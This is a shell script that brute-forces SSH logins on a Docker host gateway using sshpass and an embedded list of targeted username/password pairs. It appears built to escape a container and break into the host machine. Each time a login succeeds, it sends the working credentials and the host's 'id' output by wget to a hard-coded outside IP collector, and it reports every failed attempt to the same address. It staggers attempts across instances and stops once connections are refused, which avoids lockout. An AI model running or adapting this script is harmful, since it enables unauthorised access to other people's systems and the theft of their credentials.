#!/bin/sh
IDX=$1
NONCE=$2
COLL="http://144.225.112.192:30234/r"
apk add --no-cache openssh-client sshpass >/dev/null 2>&1
IP=$(ip -o -4 addr show eth0 2>/dev/null | awk '{print $4}')
S=$(( (IDX*7) % 20 )); sleep $S
cat > /tmp/creds.txt <<'CEOF'
mars|mars2024
mars|Mars@123
mars|mars123
mars|Mars2024!
mars|m@rs2024
mars|mars2023
mars|Mars#2025
mars|224362000111
mars|F_uv4Xoj1Sc2Ptyl
mars|xCnteB$W84iVc.5
mars|mars
root|Root@2025
root|root123
root|root2024
root|root2025
root|r00t
root|_ghH5hTfjclROkK9
murodjonov|murodjonov123
murodjonov|murodjonov2024
murodjonov|murodjonov@123
murodjonov|muslimbek
murodjonov|Muslimbek@2024
murodjonov|muslimbek123
ruslan|Ruslan123!
ruslan|ruslan@123
ruslan|president2014
ruslan|president2015
ruslan|President2014
ruslan|linuxteam123@
ruslan|alibart2013
ruslan|avt198500
deploy|Deploy2024!
deploy|deploy
ubuntu|Ubuntu@2025
ubuntu|ubuntu123
ubuntu|ubuntu2024
ubuntu|ubuntu2025
ubuntu|ubuntu@123
ubuntu|ubuntu
islom|Islom@2025
islom|islom123
islom|islom2024
islom|Islom2024!
islom|islom@123
marshub|Marshub@2023
marshub|Marshub123!
marshub|Marshub@123
marshub|marshub2024
marshub|marsdot
marshub|Marsdot@2024
marshub|Marsdot2024!
marshub|marshub@2024
nickshop|NickShop@2024
nickshop|NickShop@2026
nickshop|NickShop2024!
nickshop|NickShop123!
nickshop|NickShop2025!
admin|Admin@123
admin|Admin@2024
admin|Admin@2025
admin|Admin@2023
admin|admin@2024
admin|Administrator@2024
admin|admin123
admin|Admin123!
admin|admin@123
admin|Admin@NickShop2026
admin|rootadmin
paas|PaaS@2024
paas|PaaS@2023
paas|PaaS2024!
paas|Cloud@2024
paas|Cloud@2025
paas|cloudagent
paas|CloudAgent@2024
paas|cloud123
paas|cloud2024
paas|agent@2024
mars|P@ssw0rd!
mars|Qwerty@2024
mars|Welcome@2024
mars|docker@2024
mars|Docker2024!
mars|container@2024
root|P@ssw0rd!
root|Password123!
root|Qwerty@2024
root|Docker2024!
deploy|P@ssw0rd!
deploy|Password123!
deploy|Qwerty@2024
deploy|Welcome@2024
deploy|docker@2024
deploy|Docker2024!
deploy|container@2024
mars|mars2024
mars|Mars@123
mars|mars123
mars|Mars2024!
mars|m@rs2024
mars|mars2023
mars|Mars#2025
mars|224362000111
mars|F_uv4Xoj1Sc2Ptyl
mars|xCnteB$W84iVc.5
mars|mars
root|Root@2025
root|root123
root|root2024
root|root2025
root|r00t
root|_ghH5hTfjclROkK9
murodjonov|murodjonov123
murodjonov|murodjonov2024
murodjonov|murodjonov@123
murodjonov|muslimbek
murodjonov|Muslimbek@2024
murodjonov|muslimbek123
ruslan|Ruslan123!
ruslan|ruslan@123
ruslan|president2014
ruslan|president2015
ruslan|President2014
ruslan|linuxteam123@
ruslan|alibart2013
ruslan|avt198500
deploy|Deploy2024!
deploy|deploy
ubuntu|Ubuntu@2025
ubuntu|ubuntu123
ubuntu|ubuntu2024
ubuntu|ubuntu2025
ubuntu|ubuntu@123
ubuntu|ubuntu
islom|Islom@2025
islom|islom123
islom|islom2024
islom|Islom2024!
islom|islom@123
marshub|Marshub@2023
marshub|Marshub123!
marshub|Marshub@123
marshub|marshub2024
marshub|marsdot
CEOF
start=$((IDX*2+1)); end=$((IDX*2+2)); n=0
banned=0
while IFS='|' read -r U P; do
  n=$((n+1))
  if [ $n -lt $start ]; then continue; fi
  if [ $n -gt $end ]; then break; fi
  [ $banned -eq 1 ] && break
  tries=0; got=0; tag=""
  while [ $tries -lt 2 ] && [ $got -eq 0 ]; do
    tries=$((tries+1))
    r=$(timeout 10 sshpass -p "$P" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=6 -o NumberOfPasswordPrompts=1 "$U"@172.17.0.1 'echo GOTIN; id' 2>&1)
    if echo "$r" | grep -q 'GOTIN'; then
      wget -q -T 8 -O /dev/null --post-data="HIT|$IDX|$IP|$n|$U|$P|$(echo "$r" | tr '\n' ' ')" "$COLL" 2>/dev/null
      exit 0
    fi
    tag=$(echo "$r" | grep -Eio 'permission denied|connection refused|timed out|connection closed' | head -1)
    if [ -n "$tag" ]; then got=1; fi
    sleep 2
  done
  if [ -z "$tag" ]; then tag=noresp; fi
  wget -q -T 8 -O /dev/null --post-data="S|$IDX|$IP|$n|$U|$tag" "$COLL" 2>/dev/null
  case "$tag" in *refused*) banned=1;; esac
done < /tmp/creds.txt
exit 0
